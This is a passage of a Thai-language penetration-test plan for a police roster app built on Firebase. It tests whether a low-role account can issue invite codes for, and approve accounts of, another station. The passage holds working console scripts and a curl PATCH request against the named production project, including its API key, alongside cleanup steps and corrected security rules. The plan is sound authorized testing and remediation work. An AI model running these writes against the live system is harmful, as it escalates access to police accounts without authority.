- บัญชี 'เหยื่อข้ามสถานี' แบบใช้แล้วทิ้ง V_B สำหรับ Test B: role ระดับต่ำ, station = สถานี B (ต่างจาก A), active = false (pending) ต้องเป็นบัญชีทดสอบที่อาจารย์เตรียมให้หรือผู้ทดสอบสมัครเองเป็นบัญชีทิ้ง ห้ามใช้บัญชีตำรวจจริงเด็ดขาด ต้องทราบ V_B_UID
- รหัสสถานีที่ใช้ได้จริง 2 ค่า: MY_STATION (A) และ OTHER_STATION (B) ที่ rules/แอปรู้จักและต่างกันจริง อ่านค่า B ที่ถูกต้องจากเรคคอร์ดสถานี B ที่มีอยู่ (เช่นจาก roster/users ของสถานี B) หรือขอจากอาจารย์ ต้องยืนยันว่าเป็นฟิลด์เดียวกับที่ rules ใช้แบ่งสถานี (station หรือ unitId/unitCode — ดู Step 1)
- ล็อกอินที่ https://police-rtm62-cr.web.app/ เป็นบัญชี A, เปิด Chrome DevTools Console, มี firebase.firestore() และ firebase.auth().currentUser พร้อมใช้, ออนไลน์ตลอดการทดสอบ (navigator.onLine === true), ยืนยัน currentUser.uid คือบัญชี A
- มีหนังสืออนุญาตจากอาจารย์ (instructor written permission) และทำในขอบเขตที่ได้รับอนุญาตเท่านั้น

**เครื่องมือ:**
- Chrome DevTools Console (ล็อกอินเป็นบัญชี DUTY_20 ของสถานี A; Firebase compat SDK v10.12.2 เปิดเป็น firebase.firestore() / firebase.auth())
- curl (ทางเลือก: REST PATCH เอกสาร เพื่อเก็บหลักฐาน HTTP 200 vs 403 แบบดิบ ต้องใช้ ID token ของบัญชี A)
- Burp Suite (ทางเลือก: proxy เบราว์เซอร์เพื่อบันทึก request/response ของการเขียนเป็นหลักฐาน)
- Firebase Local Emulator Suite (ทางเลือก: โหลด firestore.rules สำเนาเพื่อ re-verify การแก้ก่อน deploy จริง)

**ขั้นตอน:**

**1. อ่านซอร์ส client เพื่อคัดลอก 'รูปร่างเอกสาร' จริงของ invite และ approval และยืนยัน 'ชื่อฟิลด์สถานี' ที่ใช้จริง (read-only ปลอดภัยที่สุด ไม่ไปอ่าน invite code จริงของผู้อื่น) เปิด DevTools -> Sources -> rtm-firebase.js ดู ~line 699 (signup set), ~line 731/740 (inviteCodes set/update), ~line 746 (approval update) จดชื่อฟิลด์/ค่าที่แอปเขียนจริง (โดยเฉพาะว่าใช้ station หรือ unitId/unitCode เป็นตัวแบ่งสถานี และ approval set ฟิลด์ใดบ้างนอกจาก active/approvedBy) แล้วนำไปแทนที่ฟิลด์ตัวอย่างในขั้นถัดไปให้ตรงทุกตัว**

```js
// DevTools -> Sources -> open rtm-firebase.js
// copy the app's OWN write shapes verbatim:
//   ~line 699        -> signup users/{uid}.set(...)  (which fields; is active set false?)
//   ~line 731 / 740  -> inviteCodes .set()/.update() (invite doc shape + exact station field name)
//   ~line 746        -> account approval .update()    (exact approval field set, e.g. {active:true, approvedBy})
// Decide the TENANT KEY FIELD (station vs unitId vs unitCode) and reuse that exact name everywhere below.
```

_ผลที่ควรเห็น:_ ทราบชุดฟิลด์จริงของ invite doc, approval update, และชื่อฟิลด์สถานีที่ rules น่าจะใช้ เพื่อให้ control write มีรูปร่างถูกต้อง (กันผลลบลวงจากฟิลด์ไม่ครบ/ชื่อฟิลด์ผิด)

**2. ยืนยันตัวตนผู้กระทำการและสถานะออนไลน์: อ่าน users/{uid} ของบัญชี A จากฝั่งเซิร์ฟเวอร์ ต้องได้ role=DUTY_20, station=สถานี A, active=true และเก็บ uid/station ไว้ใน window._poc สำหรับขั้นถัดไป**

```js
(async () => {
  console.log('online?', navigator.onLine); // must be true
  const db = firebase.firestore();
  const uid = firebase.auth().currentUser.uid;
  const me = (await db.collection('users').doc(uid).get({source:'server'})).data();
  window._poc = { uid, station: me.station };
  console.log('ACTOR role/station/active:', me.role, '/', me.station, '/', me.active);
})();
```

_ผลที่ควรเห็น:_ log แสดง online?=true, role = DUTY_20, station = สถานี A, active = true ถ้า role เป็น ADMIN/DEPUTY_CMDR/CENTER_191/STATION_CMD ให้หยุด (จะเป็นผลบวกลวง เพราะบทบาทเหล่านี้ข้ามสถานีได้โดยออกแบบ — DUTY_20 เท่านั้นที่เป็นขอบเขตที่ถูกต้องของ F-05)

**3. (Control A) ออก invite code ให้ 'สถานีตนเอง' (station = MY_STATION) ด้วยรูปร่างเอกสารเดียวกับที่จะใช้ข้ามสถานี เพื่อยืนยันว่า role+รูปร่างเอกสารนี้เขียนได้ปกติ ทำให้ตัวแปรที่เหลือมีแค่ 'station' อย่างเดียว**

```js
(async () => {
  const db = firebase.firestore();
  const { uid, station } = window._poc;
  const OWN_ID = 'ZZ-PENTEST-F05-OWN-' + Date.now();
  window._poc.OWN_ID = OWN_ID;
  try {
    await db.collection('inviteCodes').doc(OWN_ID).set({
      code: OWN_ID, station: station, role: 'PATROL_MOBILE',
      createdBy: uid, createdAt: firebase.firestore.FieldValue.serverTimestamp(),
      note: 'PENTEST F-05 control (own station) - delete me'
    }); // <-- replace with REAL fields/field-names found in Step 1
    console.log('CONTROL A own-station invite SUCCEEDED (expected). id=', OWN_ID);
  } catch (e) { console.log('CONTROL A own-station invite BLOCKED ->', e.code, e.message); }
})();
```

_ผลที่ควรเห็น:_ ควร SUCCEEDED ถ้า BLOCKED แปลว่ารูปร่างเอกสาร/ชื่อฟิลด์/role ไม่ถูก (หรือการออกโค้ดปิดสำหรับ role นี้) ต้องแก้ก่อน มิฉะนั้นผล BLOCKED ใน Step 4 จะเป็นผลลบลวง (สรุป secure ผิด) จด OWN_ID ไว้ลบใน cleanup

**4. (Test A) ออก invite code 'ข้ามสถานี' โดยตั้ง station = OTHER_STATION (สถานี B) คงรูปร่างเอกสารเดิมทุกอย่าง เปลี่ยนเฉพาะ station**

```js
(async () => {
  const db = firebase.firestore();
  const { uid, station } = window._poc;
  const OTHER_STATION = 'REPLACE_WITH_STATION_B_CODE'; // valid, recognized, != MY_STATION
  if (OTHER_STATION === station) { console.warn('STOP: Station B equals actor station'); return; }
  const X_ID = 'ZZ-PENTEST-F05-XSTN-' + Date.now();
  window._poc.X_ID = X_ID;
  try {
    await db.collection('inviteCodes').doc(X_ID).set({
      code: X_ID, station: OTHER_STATION, role: 'PATROL_MOBILE',
      createdBy: uid, createdAt: firebase.firestore.FieldValue.serverTimestamp(),
      note: 'PENTEST F-05 cross-station - delete me'
    });
    console.log('TEST A cross-station invite SUCCEEDED (POTENTIAL VULN). id=', X_ID);
  } catch (e) { console.log('TEST A cross-station invite BLOCKED ->', e.code, e.message); }
})();
```

_ผลที่ควรเห็น:_ SUCCEEDED = อาจเป็นช่องโหว่ (ไปยืนยันต่อ Step 5) / BLOCKED -> code 'permission-denied' = ปลอดภัย (แปลผลได้ก็ต่อเมื่อ Control A ใน Step 3 ผ่านแล้วเท่านั้น) จด X_ID ไว้ลบใน cleanup

**5. (Verify A) อ่านเอกสาร invite ข้ามสถานีจากฝั่งเซิร์ฟเวอร์ เพื่อกันผลบวกลวงจาก local latency-compensation ยืนยันว่าเซิร์ฟเวอร์รับเขียนจริงและคงอยู่**

```js
(async () => {
  const db = firebase.firestore();
  const snap = await db.collection('inviteCodes').doc(window._poc.X_ID).get({source:'server'});
  console.log('server has X_ID?', snap.exists, '| station:', snap.data() && snap.data().station);
})();
```

_ผลที่ควรเห็น:_ vulnerable -> exists:true และ station = สถานี B (หลักฐานชิ้นสำคัญของ Test A) / secure -> exists:false (เมื่อ Step 4 ถูก block)

**6. (ทางเลือก REST/curl เพื่อเก็บหลักฐานดิบ 200 vs 403) ดึง ID token ของบัญชี A แล้วส่ง PATCH สร้างเอกสาร invite ข้ามสถานีผ่าน Firestore REST ต้องใส่ฟิลด์ให้ 'ครบเท่ากับ Control A' (รวม createdBy = uid ของ A) มิฉะนั้นถ้าถูกปฏิเสธจะแยกไม่ออกว่าเพราะ station หรือเพราะฟิลด์ไม่ครบ หมายเหตุ: ID token เป็นความลับ ต้องปิดบังในภาพหน้าจอ และเอกสาร ...XSTN-REST ถูกรวมใน cleanup แล้ว**

```bash
# In DevTools console get a short-lived token (SECRET - redact in screenshots) and your uid:
#   copy(await firebase.auth().currentUser.getIdToken())  ;  firebase.auth().currentUser.uid
TOKEN='PASTE_ID_TOKEN'
ACTOR_UID='PASTE_ACTOR_UID'
PROJECT='police-rtm62-cr'
KEY='AIzaSyAjLO8ryp2-UM7_dLJ9KbPCsNYzk_f-HSc'
curl -sD - -o /dev/null -X PATCH \
  "https://firestore.googleapis.com/v1/projects/$PROJECT/databases/(default)/documents/inviteCodes/ZZ-PENTEST-F05-XSTN-REST?key=$KEY" \
  -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
  --data '{"fields":{"code":{"stringValue":"ZZ-PENTEST-F05-XSTN-REST"},"station":{"stringValue":"STATION_B_CODE"},"role":{"stringValue":"PATROL_MOBILE"},"createdBy":{"stringValue":"'$ACTOR_UID'"},"note":{"stringValue":"PENTEST F-05 REST - delete me"}}}'
```

_ผลที่ควรเห็น:_ HTTP/2 200 = เซิร์ฟเวอร์รับเขียน (อาจเป็นช่องโหว่) / HTTP/2 403 พร้อม status PERMISSION_DENIED = ปลอดภัย / 401 = token หมดอายุหรือไม่ได้แนบ ให้ดึงใหม่ (ไม่ใช่ข้อสรุปด้านความปลอดภัย)

**7. (Test B setup) อ่านบัญชีเหยื่อทดสอบทั้งสอง (V_A สถานีตนเอง, V_B สถานี B) จากฝั่งเซิร์ฟเวอร์ เก็บค่าก่อนหน้าไว้สำหรับ revert แบบตรงค่าเดิม และยืนยันว่าทั้งคู่ pending จริง**

```js
(async () => {
  const db = firebase.firestore();
  const V_A_UID = 'REPLACE_WITH_OWN_STATION_PENDING_UID';   // station = A
  const V_B_UID = 'REPLACE_WITH_OTHER_STATION_PENDING_UID'; // station = B
  window._poc.V_A_UID = V_A_UID; window._poc.V_B_UID = V_B_UID;
  const a = (await db.collection('users').doc(V_A_UID).get({source:'server'})).data();
  const b = (await db.collection('users').doc(V_B_UID).get({source:'server'})).data();
  window._poc.aBefore = a; window._poc.bBefore = b;
  console.log('V_A before -> station:', a.station, '| active:', a.active, '| approvedBy:', a.approvedBy);
  console.log('V_B before -> station:', b.station, '| active:', b.active, '| approvedBy:', b.approvedBy);
})();
```

_ผลที่ควรเห็น:_ V_A: station = สถานี A, active:false; V_B: station = สถานี B, active:false; ทั้งคู่ approvedBy ว่าง/ไม่มี ถ้า active เป็น true อยู่แล้ว แปลว่าไม่ pending ให้ตั้งบัญชีทดสอบใหม่

**8. (Control B) อนุมัติเหยื่อ 'สถานีตนเอง' V_A: อัปเดต active:true, approvedBy = uid ของ actor (เลียนแบบ ~line 746) เพื่อยืนยันว่า DUTY_20 A อนุมัติบัญชีสถานีตนเองได้จริง — ทำให้ตัวแปรเดียวที่เหลือใน Test B คือ station**

```js
(async () => {
  const db = firebase.firestore();
  const { uid, V_A_UID } = window._poc;
  try {
    await db.collection('users').doc(V_A_UID).update({ active: true, approvedBy: uid });
    console.log('CONTROL B own-station approval SUCCEEDED (expected)');
  } catch (e) { console.log('CONTROL B own-station approval BLOCKED ->', e.code, e.message); }
})();
```

_ผลที่ควรเห็น:_ ควร SUCCEEDED ถ้า BLOCKED แปลว่า role/ฟิลด์/เงื่อนไข approvedBy ไม่ถูก ไม่ใช่เรื่อง station ต้องแก้ก่อน มิฉะนั้นผล BLOCKED ของ Step 9 เป็นผลลบลวง (จำกัดฟิลด์ที่เขียนไว้แค่ active/approvedBy ให้ตรงกับ revert ใน cleanup)

**9. (Test B) อนุมัติ 'ข้ามสถานี' V_B: อัปเดต users/{V_B_UID} ให้ active:true และ approvedBy = uid ของ actor ตั้ง approvedBy เป็น uid ตนเองเพื่อให้การถูกปฏิเสธ (ถ้ามี) เกิดจาก station mismatch ไม่ใช่เงื่อนไข approvedBy**

```js
(async () => {
  const db = firebase.firestore();
  const { uid, V_B_UID } = window._poc;
  try {
    await db.collection('users').doc(V_B_UID).update({ active: true, approvedBy: uid });
    console.log('TEST B cross-station approval SUCCEEDED (POTENTIAL VULN)');
  } catch (e) { console.log('TEST B cross-station approval BLOCKED ->', e.code, e.message); }
})();
```

_ผลที่ควรเห็น:_ SUCCEEDED = อาจเป็นช่องโหว่ (ยืนยันต่อ Step 10) / BLOCKED -> code 'permission-denied' = ปลอดภัย (แปลผลได้ก็ต่อเมื่อ Control B ใน Step 8 ผ่านแล้วเท่านั้น)

**10. (Verify B) อ่าน users ของทั้ง V_A และ V_B จากฝั่งเซิร์ฟเวอร์ ยืนยันว่า control สถานีตนเองคงอยู่จริง และดูว่าการเปลี่ยนข้ามสถานีคงอยู่บนเซิร์ฟเวอร์หรือไม่ (ไม่ใช่แค่ cache)**

```js
(async () => {
  const db = firebase.firestore();
  const a = (await db.collection('users').doc(window._poc.V_A_UID).get({source:'server'})).data();
  const b = (await db.collection('users').doc(window._poc.V_B_UID).get({source:'server'})).data();
  console.log('V_A after (control) -> active:', a.active, '| approvedBy:', a.approvedBy);
  console.log('V_B after (cross)   -> active:', b.active, '| approvedBy:', b.approvedBy);
})();
```

_ผลที่ควรเห็น:_ vulnerable -> V_B active:true และ approvedBy = uid ของ actor (DUTY_20 สถานี A เปิดใช้งานบัญชีสถานี B สำเร็จ) ขณะที่ V_A ก็ active:true (control) / secure -> V_A active:true (control ผ่าน) แต่ V_B ไม่เปลี่ยน (active:false)

**11. รัน cleanup ทันทีหลังเก็บหลักฐานครบ (ดูสคริปต์เต็มในฟิลด์ cleanup) ลบ invite ทดสอบทุกตัว (own-station, cross-station, REST ถ้าใช้) และ revert บัญชีเหยื่อทั้ง V_A และ V_B กลับสู่สถานะ pending เดิม**

```js
// paste the script from the "cleanup" field now (same console session, online)
```

_ผลที่ควรเห็น:_ invite ทดสอบถูกลบ (server exists?=false) และเหยื่อทั้งคู่กลับเป็น active:false/approvedBy เดิม ระบบจริงไม่มีการเปลี่ยนแปลงค้างไว้ (ถ้าลบ/revert ไม่สำเร็จ ให้บันทึก id/ค่าเดิม/timestamp แล้วแจ้งแอดมิน/อาจารย์ทันที)


**❌ ผลเมื่อมีช่องโหว่:** มีการเขียนข้ามสถานีอย่างน้อยหนึ่งอย่างถูกเซิร์ฟเวอร์ยอมรับ โดย control ของสถานีตนเองในชุดเดียวกันต้องสำเร็จด้วย: Test A — Control A (own-station invite) สำเร็จ และเอกสาร inviteCodes ที่ station=สถานี B ถูกสร้าง (promise resolve ไม่มี error และการอ่านซ้ำจาก source:'server' พบเอกสารที่ station=B) และ/หรือ REST ตอบ HTTP 200; และ/หรือ Test B — Control B (own-station approval ของ V_A) สำเร็จ และ users ของ V_B (pending สถานี B) เปลี่ยนเป็น active:true พร้อม approvedBy = uid ของ DUTY_20 สถานี A (ยืนยันด้วยการอ่านซ้ำจากเซิร์ฟเวอร์) ผลนี้พิสูจน์ว่า firestore.rules ไม่ได้ผูกการออกโค้ด/การอนุมัติไว้กับ station ของผู้กระทำการ ทำให้ DUTY_20 สถานีเดียวสามารถออก invite code และเปิดใช้งานบัญชีให้สถานีใดก็ได้ (horizontal privilege escalation ข้ามสถานี และ bypass การควบคุมอนุมัติแบบผูกสถานีของ FR-106) — ถือเป็น finding จริง

**✅ ผลเมื่อปลอดภัย:** การเขียนข้ามสถานีทั้งสอง (Test A invite และ Test B approval) ถูกเซิร์ฟเวอร์ปฏิเสธด้วย FirebaseError code 'permission-denied' (REST: HTTP 403 สถานะ PERMISSION_DENIED) ในขณะที่ control ของสถานีตนเองทั้งสอง (Step 3 Control A และ Step 8 Control B) สำเร็จ และการอ่านซ้ำจากเซิร์ฟเวอร์แสดงว่าไม่มีการสร้าง invite ข้ามสถานี และ V_B ยังคง active:false เงื่อนไขสำคัญคือการปฏิเสธต้องเจาะจงที่ station mismatch (control ผ่าน แต่ข้ามสถานีไม่ผ่าน) จึงสรุปได้ว่า rules บังคับการผูกสถานีตาม NFR-21/FR-106 = ปลอดภัย หมายเหตุ: ถ้า control ตัวใดถูกปฏิเสธด้วย ผลลัพธ์ของชุดนั้นถือว่า inconclusive ไม่ใช่ secure ต้องแก้รูปร่างเอกสาร/ชื่อฟิลด์สถานี/role แล้วทดสอบใหม่

**หลักฐานที่ต้องเก็บ:**
- ภาพ console ของ Step 2 ที่แสดง online?=true, role=DUTY_20, station=สถานี A, active=true (ปิดบัง name/email ถ้าแสดง full doc; uid ปิดบางส่วนได้)
- ภาพ console ของ Step 3 (CONTROL A own-station SUCCEEDED) และ Step 4 (TEST A result line) ในภาพเดียวกันเพื่อแสดง control-vs-cross
- ภาพ console ของ Step 5 ที่แสดง server has X_ID? true | station: <สถานี B> (หลักฐานชิ้นหลักของ Test A)
- ภาพ console ของ Step 7 (V_A/V_B before: station, active:false), Step 8 (CONTROL B SUCCEEDED), Step 9 (TEST B result) และ Step 10 (V_A after active:true [control] vs V_B after active:true/false [cross]) — ปิดบัง name/email/เบอร์โทร/callsign ที่ระบุตัวบุคคล แม้เป็นบัญชีทดสอบก็ปิดบังเป็นนิสัย
- ค่าบันทึกสำหรับ audit/cleanup: รหัสสถานี A และ B, OWN_ID, X_ID, V_A_UID, V_B_UID, และ timestamp ของแต่ละการเขียน
- (ถ้าใช้ REST) คำสั่ง curl และบรรทัดสถานะ HTTP (HTTP/2 200 vs 403) — ปิดบัง Bearer ID token ในส่วน Authorization และ token ใด ๆ ที่ getIdToken() พิมพ์ออกมา
- (ถ้าคอลเลกชัน audit บันทึกการเขียนเหล่านี้) ภาพเอกสาร audit ที่ถูกสร้าง เพื่อแสดงว่ามีการบันทึกการกระทำข้ามสถานี แต่ห้ามใช้ audit เป็นข้อสรุปเดียวเพราะมันถูกเขียนฝั่ง client (ปลอม/งดได้)
- ข้อเตือนการปิดบัง (PII): จับภาพเฉพาะเอกสารทดสอบ + เอกสารของ actor + V_A/V_B เท่านั้น ห้ามจับภาพเรคคอร์ดของเจ้าหน้าที่คนอื่น ปิดบังชื่อ อีเมล เบอร์โทร callsign ส่วนบุคคล และ bearer token ทุกครั้ง

**🧹 การคืนค่า (Cleanup):** บังคับทำทันทีหลังเก็บหลักฐานครบ (ออนไลน์ ใน console session เดิม) เพราะ invite code ที่ค้างอยู่แม้ของสถานีตนเองก็เป็นโค้ดใช้สมัครได้จริง ต้องลบให้หมด และบัญชีเหยื่อทั้ง V_A/V_B ต้อง revert กลับสู่ค่าเดิมเป๊ะ หากลบ/revert ไม่สำเร็จ (เช่น rules ยอมให้ create แต่ไม่ยอม delete ข้ามสถานี) ให้บันทึก id/ค่าเดิม/timestamp แล้วแจ้งแอดมิน/อาจารย์ให้ลบทันที เพราะ invite ข้ามสถานีที่ค้างอยู่สามารถถูกนำไป redeem ได้ หลังจบการทดสอบให้อาจารย์ลบบัญชีเหยื่อแบบใช้แล้วทิ้งทั้ง V_A และ V_B ทิ้งทั้งบัญชี\n\n(async () => {\n  const db = firebase.firestore();\n  const p = window._poc || {};\n  // 1) delete all test invite docs (own-station control + cross-station + optional REST doc)\n  for (const id of [p.OWN_ID, p.X_ID, 'ZZ-PENTEST-F05-XSTN-REST'].filter(Boolean)) {\n    try { await db.collection('inviteCodes').doc(id).delete(); console.log('deleted', id); }\n    catch (e) { console.log('COULD NOT DELETE', id, '->', e.code, '(ask admin to remove this doc BEFORE it can be redeemed)'); }\n  }\n  for (const id of [p.OWN_ID, p.X_ID].filter(Boolean)) {\n    console.log(id, 'still exists?', (await db.collection('inviteCodes').doc(id).get({source:'server'})).exists);\n  }\n  // 2) revert each victim to its exact prior pending state (Step 8/9 only touched active+approvedBy)\n  const reverts = [ [p.V_A_UID, p.aBefore], [p.V_B_UID, p.bBefore] ];\n  for (const [uid, prior] of reverts) {\n    if (!uid) continue;\n    try {\n      const pr = prior || {};\n      const restore = { active: (pr.active === undefined ? false : pr.active),\n        approvedBy: (pr.approvedBy === undefined\n          ? firebase.firestore.FieldValue.delete()   // field was absent before -> remove it\n          : pr.approvedBy) };                         // restore exact prior value\n      await db.collection('users').doc(uid).update(restore);\n      const v = (await db.collection('users').doc(uid).get({source:'server'})).data();\n      console.log('restored', uid, '-> active:', v.active, '| approvedBy:', v.approvedBy);\n    } catch (e) { console.log('revert FAILED for', uid, '->', e.code, '-- escalate to instructor with UID + before-state'); }\n  }\n})();\n\n// 3) post-test: instructor hard-deletes the disposable V_A and V_B test accounts entirely.\n// 4) if any cross-station invite could not be deleted, an admin must remove it before redemption; record IDs/timestamps in the report.

**⚠️ กับดัก False-Positive/Negative:** กับดักที่ทำให้สรุปผิด: (1) บทบาท actor ผิด — ถ้าบัญชีที่อาจารย์ให้เป็น ADMIN/DEPUTY_CMDR/CENTER_191/STATION_CMD การเขียนข้ามสถานีที่สำเร็จอาจเป็นเรื่องคาดหมายและไม่ใช่ F-05 ต้องยืนยัน Step 2 ว่าเป็น DUTY_20 + สถานีเดียวเท่านั้น (2) สถานีซ้ำแฝง / ฟิลด์สถานีผิดตัว — ต้องแน่ใจว่า OTHER_STATION เป็นรหัสสถานีจริงที่ 'ต่าง' จากของ actor และเป็น 'ฟิลด์เดียวกับที่ rules ใช้แบ่งสถานี' ถ้าแอปใช้ unitId/unitCode แทน station (ดู Step 1) การตั้งค่าผิดฟิลด์จะทำให้ผลไม่สื่อความ (3) ผลบวกลวงจาก local latency-compensation — compat SDK ใส่ค่าในเครื่องชั่วคราวก่อนเซิร์ฟเวอร์ตอบ ต้องยืนยันด้วยการอ่าน source:'server' เสมอ (Step 5/10) นับเป็น vulnerable เฉพาะเมื่อเซิร์ฟเวอร์ยืนยันว่าคงอยู่จริง ส่วน permission-denied มาจากเซิร์ฟเวอร์จึงเป็นสัญญาณ secure ที่เชื่อถือได้ (4) ปฏิเสธด้วยเหตุผลอื่น (ผลลบลวง -> สรุป 'secure' ผิด) — การเขียนอาจถูกบล็อกเพราะ field validation, ฟิลด์จำเป็นขาด, ชื่อฟิลด์ผิด หรือเงื่อนไข approvedBy!=uid ไม่ใช่เพราะ station control จึงมี control แยกทั้ง 2 ชุด: Control A (Step 3) สำหรับ invite และ Control B (Step 8) สำหรับ approval ทั้งคู่ต้องสำเร็จก่อนจึงจะแปลผล BLOCKED ของ Step 4/9 ว่าเป็นการผูกสถานีจริง ถ้า control ตัวใดล้มเหลว ผลของชุดนั้นเป็น inconclusive (5) offline/queued writes — ถ้าเบราว์เซอร์ออฟไลน์ promise จะไม่ resolve (ค้าง) หรือ get(server) จะ throw unavailable ต้องทำตอนออนไลน์ (Step 2 เช็ค navigator.onLine) และยืนยันด้วย server read เสมอ (6) อย่าสรุป 'secure' จากการที่ UI ซ่อนปุ่มข้ามสถานี — ต้องยิงตรงที่ Firestore (console/REST) เพราะ UI ฝั่ง client ไม่ใช่ขอบเขตความปลอดภัยในสถาปัตยกรรมนี้ (7) rules อาจ 'อ่าน request.resource.data.station' แทน actor().station — ถ้าเป็นเช่นนั้น การข้ามสถานีจะสำเร็จแม้ดูเหมือนมี station check (เพราะเชื่อค่าที่ client ส่งมา) นี่คือช่องโหว่ ไม่ใช่ความปลอดภัย (8) ใช้ get({source:'server'}) ทุกครั้งสำหรับ before/after/verify เพื่อไม่ให้ cache หลอก

**🛠️ เชื่อมกับการแก้ไข:** แก้ที่ firestore.rules: ผูกการ create/update/delete ของ inviteCodes และการ update (อนุมัติ) ของ users ไว้กับ station ของผู้กระทำการ โดยอ่าน role/station ของ actor จากฝั่งเซิร์ฟเวอร์ด้วย get() เท่านั้น ห้ามเชื่อ station ที่ client ส่งมาใน request.resource (ปลอมได้) จำกัดฟิลด์ที่แก้ได้ตอนอนุมัติด้วย diff().affectedKeys().hasOnly([...]) ให้ตรงกับฟิลด์จริงที่แอปเขียน (~line 746) และบังคับ approvedBy == request.auth.uid กับ target.station == actor.station สำคัญ: snippet ด้านล่างเป็นแนวทาง ต้องรวมเข้ากับ allow read/create/self-update ที่มีอยู่ มิฉะนั้นจะทำให้ reads, signup และการเขียน lastLoginAt ของผู้ใช้เองพัง และต้องคง NFR-21 ที่จำกัดการอ่านตามสถานี หมายเหตุ: ข้อจำกัด DEPUTY_CMDR แบบ callsign-only (ซ่อน PII) บังคับด้วย rules ระดับเอกสารล้วนไม่ได้ ต้องใช้คอลเลกชัน projection แยกหรือ Cloud Function และควรย้าย issuance/approval ไป Cloud Function + custom claims พร้อมล็อกไม่ให้ผู้ใช้แก้ role/station/active ของตนเอง (FR-106) เป็น defense-in-depth จากนั้น re-verify ด้วย Firebase Emulator: Control A/B ต้องผ่าน, Test A/B ต้องได้ permission-denied\n\nrules_version = '2';\nservice cloud.firestore {\n  match /databases/{database}/documents {\n    function actor() { return get(/databases/$(database)/documents/users/$(request.auth.uid)).data; }\n    function signedIn() { return request.auth != null; }\n    function isAdmin() { return signedIn() && actor().role == 'ADMIN'; }\n    function isApprover() { return signedIn() && actor().active == true && actor().role in ['DUTY_20','STATION_CMD']; }\n\n    match /users/{uid} {\n      // NFR-21 reads: same-station roles -> own station; province roles -> all; always own doc\n      allow get, list: if isAdmin()\n        || (signedIn() && actor().role in ['DEPUTY_CMDR','CENTER_191'])   // province-wide; PII filtering handled outside rules\n        || (signedIn() && resource.data.station == actor().station)\n        || request.auth.uid == uid;\n      // FR-106 signup: self-create only, forced inactive, no self-granted elevation\n      allow create: if request.auth.uid == uid\n        && request.resource.data.active == false\n        && request.resource.data.approvedBy == null\n        && !(request.resource.data.role in ['ADMIN','DEPUTY_CMDR','CENTER_191','STATION_CMD','DUTY_20']);\n      // self-update: own doc, but NEVER role/station/active/approvedBy (anti self-escalation)\n      allow update: if request.auth.uid == uid\n        && request.resource.data.role       == resource.data.role\n        && request.resource.data.station    == resource.data.station\n        && request.resource.data.active     == resource.data.active\n        && request.resource.data.approvedBy == resource.data.approvedBy;\n      // approval: same-station approver flips ONLY active/approvedBy (align keys with the app write)\n      allow update: if isAdmin()\n        || ( isApprover()\n          && resource.data.station == actor().station\n          && request.resource.data.station == resource.data.station\n          && request.resource.data.role    == resource.data.role\n          && request.resource.data.approvedBy == request.auth.uid\n          && request.resource.data.diff(resource.data).affectedKeys().hasOnly(['active','approvedBy']) );\n    }\n\n    match /inviteCodes/{code} {\n      allow read:   if isAdmin() || (isApprover() && resource.data.station == actor().station);\n      allow create: if isAdmin()\n        || ( isApprover()\n          && request.resource.data.station == actor().station        // bind to ACTOR station (server-read), not client value\n          && request.resource.data.createdBy == request.auth.uid );\n      allow update: if isAdmin()\n        || ( isApprover()\n          && resource.data.station == actor().station\n          && request.resource.data.station == resource.data.station ); // no station move\n      allow delete: if isAdmin()\n        || ( isApprover() && resource.data.station == actor().station );\n    }\n  }\n}

**📝 บันทึกจากการรีวิว (adversarial):** เขียนเป็นเอกสารเท่านั้น ไม่ได้รัน/ไม่ได้ยิงเครื่องมือใด ๆ ไปที่ police-rtm62-cr, firestore.googleapis.com หรือระบบจริง ทุกอย่างอ้างอิงจากข้อเท็จจริงที่ได้รับ สิ่งที่แก้จากดราฟต์และเหตุผล: (1) Completeness/ผลลบลวง — ดราฟต์มี control เฉพาะ invite (Step 3) แต่ 'ไม่มี control สำหรับ approval' ทำให้ permission-denied ใน Test B อาจมาจาก 'DUTY_20 อนุมัติไม่ได้เลย' (role/ฟิลด์/approvedBy) แล้วสรุป secure ผิด จึงเพิ่มเหยื่อควบคุมสถานีตนเอง V_A และ Step 8 (Control B) ให้อนุมัติ V_A สำเร็จก่อน แล้วค่อย Test B ข้ามสถานีที่ V_B เพื่อแยกตัวแปรให้เหลือเฉพาะ station (2) REST false negative — ดราฟต์ส่งเฉพาะ station/role/note ถ้า rules ต้องการ createdBy==auth.uid การถูกปฏิเสธจะแยกไม่ออกว่าเพราะ station หรือฟิลด์ขาด จึงเติม code + createdBy=ACTOR_UID ให้ REST body ตรงกับ Control A (3) mapsToFix เดิมเป็น ruleset ที่ไม่สมบูรณ์/ทำแอปพัง — ไม่มี allow read (reads จะถูก default-deny ทั้งหมด), ไม่มี users create (signup พัง), ไม่มี self-update (การเขียน lastLoginAt ของผู้ใช้เองพัง) และตกการบังคับ FR-106 (active:false ตอน signup) กับการล็อก self-escalation จึงเขียนใหม่ให้ครบ สอดคล้องกัน และเพิ่มหมายเหตุว่า DEPUTY_CMDR callsign-only บังคับด้วย rules ระดับเอกสารไม่ได้ (4) ลด confidence จาก 'Medium-High' เป็น 'medium' เพราะหลักฐานเป็น client-side ล้วน สถานะจริง (vulnerable/secure) ยืนยันได้เมื่อรันเท่านั้น และ rules ปัจจุบันยังไม่เห็น (อาจผูกสถานีไว้แล้ว) — ยกเป็น high ได้เมื่อ PoC ยืนยัน server เขียนสำเร็จ (5) เพิ่ม navigator.onLine และเน้นว่า compat SDK เมื่อออฟไลน์ promise จะค้าง/ get(server) throw เพื่อกัน queued-write illusion (6) เพิ่มกับดัก 'rules อ่าน request.resource.data.station แทน actor().station' เป็นผลบวกที่ต้องตีความว่าเป็นช่องโหว่ ข้อสมมติที่ผู้ทดสอบต้องตรวจก่อนรัน: ชื่อฟิลด์ของ inviteCodes และฟิลด์สถานี (station/unitId/unitCode) และฟิลด์ตอนอนุมัติ ต้องแทนที่ด้วยค่าจริงจาก rtm-firebase.js (Step 1) ทุกขั้นเป็น read-only หรือเขียนเฉพาะข้อมูลทดสอบของผู้ทดสอบเอง มี cleanup ครบทั้ง invite และ revert V_A/V_B ไม่ทำลายข้อมูล ไม่ทำ mass operation ไม่ทำ DoS

---

## F-07 — Deep-link IDOR via ?o= / ?k= — cross-station read ของเอกสาร incident/order ผ่าน Firestore (BOLA / read-rule misconfiguration)

| | |
|---|---|
| **ความรุนแรง** | 🔴 High (Critical ถ้าอ่านได้โดยไม่ต้องล็อกอิน) |
| **ประเภท** | IDOR / Broken Object Level Authorization (BOLA) — OWASP API1:2023; Firestore security-rules read misconfiguration |
| **ความมั่นใจ** | medium |
